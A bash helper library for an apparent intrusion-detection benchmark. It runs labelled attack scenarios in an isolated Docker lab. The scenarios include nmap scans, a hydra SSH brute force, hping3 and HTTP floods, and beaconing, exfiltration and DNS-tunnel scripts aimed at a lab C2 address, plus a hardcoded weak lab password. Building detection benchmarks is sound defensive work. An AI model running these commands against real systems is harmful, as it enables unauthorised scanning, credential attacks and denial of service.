# shellcheck shell=bash
# Shared helpers of the CyberTron benchmark scripts (run_scenarios.sh, adaptivity_demo.sh).
# Source it; do not run it. The caller sets these globals before using the helpers:
#   BENCH_DIR REPO_ROOT LAB_DIR LAB_STATE_DIR LAB(array) WORK CONSOLE API AGENT_CONSOLE TS BUILD GAP
#   and, for the console helpers, EMAIL / PASSWORD (may be empty -> reuse or create a user).
# The helpers set JWT, AGENT_ID and S_* (scenario spec) as documented per function.
#
# SAFETY: every scenario targets lab addresses only (10.77.0.0/16, an internal Docker network
# with no gateway). Never change the targets to real hosts. See benchmark/README.md.

# Scenario order is the source-IP index (10.77.<repeat>.<100+index>): append new ones at the end.
# shellcheck disable=SC2034  # used by the sourcing scripts
ALL_SCENARIOS=(benign_web benign_ssh port_scan service_scan ssh_bruteforce syn_flood
  http_flood beaconing exfiltration dns_tunnel)

# Lab addresses (fixed in lab/docker-compose.yml): victim .0.10, client .0.20, attacker .0.66, c2 .0.99.
VICTIM_IP=10.77.0.10
C2_IP=10.77.0.99
LAB_PASSWORD=sunshine      # lab-only weak password of `labuser` on the victim (see victim.Dockerfile)

log() { printf '\033[1;36m[bench %s]\033[0m %s\n' "$(date +%H:%M:%S)" "$*" >&2; }
die() { printf '\033[1;31m[bench] ERROR:\033[0m %s\n' "$*" >&2; exit 1; }

now_utc() { python3 -c 'import datetime as d; print(d.datetime.now(d.timezone.utc).isoformat(timespec="milliseconds").replace("+00:00","Z"))'; }
json_get() { python3 -c 'import json,sys; d=json.load(sys.stdin); print(eval(sys.argv[1]))' "$1"; }

# api <METHOD> <path> [json-body] -> body on stdout; fails on non-2xx
api() {
  local method="$1" path="$2" body="${3:-}" code
  local args=(-sS -o "$WORK/resp" -w '%{http_code}' -X "$method" "$API$path" -H 'Accept: application/json')
  [[ -n "$body" ]] && args+=(-H 'Content-Type: application/json' --data "$body")
  [[ -n "${JWT:-}" ]] && args+=(-H "Authorization: Bearer $JWT")
  local attempt
  for attempt in 1 2 3 4 5 6 7 8; do  # ride out console restarts (connection refused / 502 / 503)
    code="$(curl "${args[@]}")" || code=000
    [[ "$code" == 000 || "$code" == 5* || "$code" == 429 ]] || break
    if (( attempt < 8 )); then
      if [[ "$code" == 429 ]]; then log "  console rate limit on $path; waiting 15s"; sleep 15
      else sleep $(( attempt * 2 )); fi
    fi
  done
  [[ "$code" != 000 ]] || die "curl $method $path failed (is the console up at $CONSOLE?)"
  [[ "$code" == 2* ]] || die "$method $path -> HTTP $code: $(head -c 300 "$WORK/resp")"
  cat "$WORK/resp"
}

# lab_exec <service> <shell-command>  (runs as root inside the lab container)
lab_exec() { "${LAB[@]}" exec -T "$1" bash -c "$2"; }

# Give a container a per-scenario source IP on its lab NIC and route traffic to <dst> from it.
# Unique source IPs make attribution exact and stop the console's alert de-duplication
# (one alert per src/dst/tier/family per 5 min) from hiding a later scenario's detection.
# shellcheck disable=SC2016  # expanded inside the container, not here
SRC_SETUP='lif=$(ip -o -4 addr show | awk '"'"'$4 ~ /^10\.77\./ {print $2; exit}'"'"'); lif=${lif%%@*}'
set_source() { # <service> <alias> <dst>
  lab_exec "$1" "$SRC_SETUP; ip addr add $2/16 dev \$lif 2>/dev/null || true; ip route replace $3/32 dev \$lif src $2"
}
clear_source() { # <service> <alias> <dst>
  lab_exec "$1" "$SRC_SETUP; ip route del $3/32 2>/dev/null || true; ip addr del $2/16 dev \$lif 2>/dev/null || true" || true
}

# scenario_spec <name> <src_alias> -> sets S_LABEL S_SERVICE S_ATTACKER S_TARGET S_ROUTE_DST S_CMD
scenario_spec() {
  local name="$1" src="$2"
  S_SERVICE=attacker; S_LABEL=attack; S_ATTACKER="$src"; S_TARGET="$VICTIM_IP"; S_ROUTE_DST="$VICTIM_IP"
  case "$name" in
    benign_web) S_SERVICE=client; S_LABEL=benign
      S_CMD="/lab/benign_web.sh $VICTIM_IP 40" ;;
    benign_ssh) S_SERVICE=client; S_LABEL=benign
      S_CMD="/lab/benign_ssh.sh $VICTIM_IP 5 $LAB_PASSWORD" ;;
    port_scan)
      S_CMD="nmap -sS -Pn -n -T4 --max-rate 400 --top-ports 1000 -e eth0 -S $src $VICTIM_IP" ;;
    service_scan)
      S_CMD="nmap -sV -Pn -n -T4 -p 21,22,25,80,443,3306,8080 -e eth0 -S $src $VICTIM_IP" ;;
    ssh_bruteforce)
      S_CMD="timeout 60 hydra -I -q -L /lab/users.txt -P /lab/passwords.txt -t 4 -f ssh://$VICTIM_IP || true" ;;
    syn_flood)
      S_CMD="timeout 40 hping3 -q -I eth0 -S -p 80 -i u2000 -c 10000 -a $src $VICTIM_IP || true" ;;
    http_flood)
      S_CMD="ab -q -n 4000 -c 20 -s 10 http://$VICTIM_IP/ | grep -E 'Complete requests|Requests per second' || true" ;;
    beaconing) S_SERVICE=victim; S_ATTACKER="$C2_IP"; S_TARGET="$src"; S_ROUTE_DST="$C2_IP"
      S_CMD="python3 /lab/beacon.py $C2_IP 60 5" ;;
    exfiltration) S_SERVICE=victim; S_ATTACKER="$C2_IP"; S_TARGET="$src"; S_ROUTE_DST="$C2_IP"
      S_CMD="python3 /lab/exfil.py $C2_IP 20 1 0.5" ;;
    dns_tunnel) S_SERVICE=victim; S_ATTACKER="$C2_IP"; S_TARGET="$src"; S_ROUTE_DST="$C2_IP"
      S_CMD="python3 /lab/dns_tunnel.py $C2_IP 40 8" ;;
    *) die "no spec for scenario $name" ;;
  esac
}

csv_quote() { local s="${1//\"/\"\"}"; printf '"%s"' "$s"; }

# check_scenarios <name>... : die on a name that is not in ALL_SCENARIOS
check_scenarios() {
  local s
  for s in "$@"; do
    [[ " ${ALL_SCENARIOS[*]} " == *" $s "* ]] || die "unknown scenario '$s' (known: ${ALL_SCENARIOS[*]})"
  done
}

# preflight: docker + python + console health
preflight() {
  command -v docker >/dev/null || die "docker is required"
  command -v python3 >/dev/null || die "python3 is required"
  docker info >/dev/null 2>&1 || die "docker daemon is not running"
  log "console: $CONSOLE (victim agent uses $AGENT_CONSOLE)"
  api GET /health >/dev/null
}

# console_login: reuse/create the benchmark user (EMAIL/PASSWORD), log in -> sets JWT,
# saves benchmark/lab/.bench-credentials.
console_login() {
  CRED_FILE="${CRED_FILE:-$LAB_DIR/.bench-credentials}"
  if [[ -z "$EMAIL" && -f "$CRED_FILE" ]]; then
    # Reuse the benchmark user of a previous run on the same console (registration is rate
    # limited to 5/hour/IP). Each run enrols a fresh agent and is scored by agent_id only.
    local prev_console
    prev_console="$(sed -n 's/^BENCH_CONSOLE=//p' "$CRED_FILE")"
    if [[ "$prev_console" == "$CONSOLE" ]]; then
      EMAIL="$(sed -n 's/^BENCH_EMAIL=//p' "$CRED_FILE")"
      PASSWORD="$(sed -n 's/^BENCH_PASSWORD=//p' "$CRED_FILE")"
      log "reusing benchmark console user $EMAIL (delete $CRED_FILE to create a new one)"
    fi
  fi
  if [[ -z "$EMAIL" ]]; then
    EMAIL="bench-$TS-$(python3 -c 'import secrets; print(secrets.token_hex(3))')@example.com"
    PASSWORD="bench-$(python3 -c 'import secrets; print(secrets.token_urlsafe(12))')"
    JWT=""
    api POST /auth/register "{\"email\":\"$EMAIL\",\"password\":\"$PASSWORD\"}" >/dev/null
    log "created throwaway console user $EMAIL"
  fi
  [[ -n "$PASSWORD" ]] || die "--email needs --password"
  JWT=""
  JWT="$(api POST /auth/login "{\"email\":\"$EMAIL\",\"password\":\"$PASSWORD\"}" | json_get 'd["access_token"]')"
  # Saved (gitignored, 0600): reused by the next run and needed to re-score (README "Re-scoring").
  ( umask 077; mkdir -p "$LAB_STATE_DIR"; printf 'BENCH_EMAIL=%s\nBENCH_PASSWORD=%s\nBENCH_CONSOLE=%s\n' \
      "$EMAIL" "$PASSWORD" "$CONSOLE" >"$CRED_FILE" )
}

# lab_up_and_enroll: (re)start the lab, enrol a fresh victim agent, wait until it ships flows,
# then stay quiet for GAP seconds. Sets AGENT_ID.
lab_up_and_enroll() {
  local enroll_token online=0 flows=0
  enroll_token="$(api POST /agents/enrollment-tokens '{}' | json_get 'd["token"]')"
  rm -rf "$LAB_STATE_DIR"
  mkdir -p "$LAB_STATE_DIR/etc"
  "${LAB[@]}" down -v --remove-orphans >/dev/null 2>&1 || true
  if [[ $BUILD -eq 1 ]]; then
    log "building lab images (first run takes a few minutes)"
    "${LAB[@]}" build -q
  fi
  log "starting lab containers"
  "${LAB[@]}" up -d --no-build >/dev/null

  log "enrolling the victim agent"
  lab_exec victim "cybertron-agent enroll --console '$AGENT_CONSOLE' --token '$enroll_token' \
    --name 'lab-victim-$TS' --config /etc/cybertron/enroll.json >/dev/null && python3 - <<'PY'
import json, os
p = '/etc/cybertron/enroll.json'
cfg = json.load(open(p))
cfg['flush_interval_s'] = 2
json.dump(cfg, open(p, 'w'), indent=2)
os.replace(p, '/etc/cybertron/agent.json')
PY"
  AGENT_ID="$(json_get 'd["agent_id"]' <"$LAB_STATE_DIR/etc/agent.json")"
  printf 'BENCH_AGENT_ID=%s\n' "$AGENT_ID" >>"$CRED_FILE"
  log "agent $AGENT_ID enrolled"

  log "warming up: waiting for the agent to come online and ship its first flows"
  for _ in $(seq 1 60); do
    lab_exec client "curl -s -o /dev/null --max-time 3 http://$VICTIM_IP/ || true"
    online="$(api GET /agents | json_get "sum(1 for a in d if a['id']=='$AGENT_ID' and a['online'])")"
    flows="$(api GET "/flows?limit=1&agent_id=$AGENT_ID" | json_get 'len(d)')"
    [[ "$online" == "1" && "$flows" -ge 1 ]] && break
    sleep 5
  done
  [[ "$online" == "1" && "${flows:-0}" -ge 1 ]] || {
    "${LAB[@]}" logs --tail 40 victim >&2 || true
    die "agent did not come online / ship flows within 5 min"
  }
  log "agent online and shipping; quiet period ${GAP}s before the first scenario"
  sleep "$GAP"
}

# run_scenario <name> <repeat-octet> <attack_log> <progress-label>
# Runs one scenario from its own alias 10.77.<octet>.<100+index> and appends its window to the log.
run_scenario() {
  local name="$1" r="$2" attack_log="$3" label="$4" idx=0 i alias_ip start end
  for i in "${!ALL_SCENARIOS[@]}"; do [[ "${ALL_SCENARIOS[$i]}" == "$name" ]] && idx=$i; done
  alias_ip="10.77.$r.$(( 100 + idx ))"
  scenario_spec "$name" "$alias_ip"
  log "$label $name ($S_LABEL) from $alias_ip via $S_SERVICE"
  set_source "$S_SERVICE" "$alias_ip" "$S_ROUTE_DST"
  start="$(now_utc)"
  if ! lab_exec "$S_SERVICE" "timeout 120 bash -c $(printf '%q' "$S_CMD")" >"$WORK/scn.out" 2>&1; then
    log "  (command exited non-zero; continuing)"
  fi
  end="$(now_utc)"
  sed 's/^/    | /' "$WORK/scn.out" | tail -n 4 >&2
  clear_source "$S_SERVICE" "$alias_ip" "$S_ROUTE_DST"
  printf '%s,%s,%s,%s,%s,%s,%s\n' "$name" "$S_LABEL" "$start" "$end" "$S_ATTACKER" "$S_TARGET" \
    "$(csv_quote "$S_SERVICE: $S_CMD")" >>"$attack_log"
}

# resolve_source auto|api|db -> prints api or db (db for a localhost console with deploy/ running)
resolve_source() {
  local src="$1"
  if [[ "$src" == "auto" ]]; then
    src=api
    if [[ "$CONSOLE" =~ ://(localhost|127\.0\.0\.1)([:/]|$) ]] &&
      [[ -n "$(docker compose -f "$REPO_ROOT/deploy/docker-compose.yml" ps -q postgres 2>/dev/null)" ]]; then
      src=db
    fi
  fi
  printf '%s' "$src"
}

# py_charts <script> [args...]: run a Python script with matplotlib if we can get it
# (host matplotlib, else `uv run --with matplotlib`), else plain python3 (charts skipped).
py_charts() {
  if python3 -c 'import matplotlib' 2>/dev/null; then
    python3 "$@"
  elif command -v uv >/dev/null 2>&1; then
    uv run -q --no-project --python 3.12 --with matplotlib==3.11.2 python "$@" || python3 "$@"
  else
    python3 "$@"
  fi
}
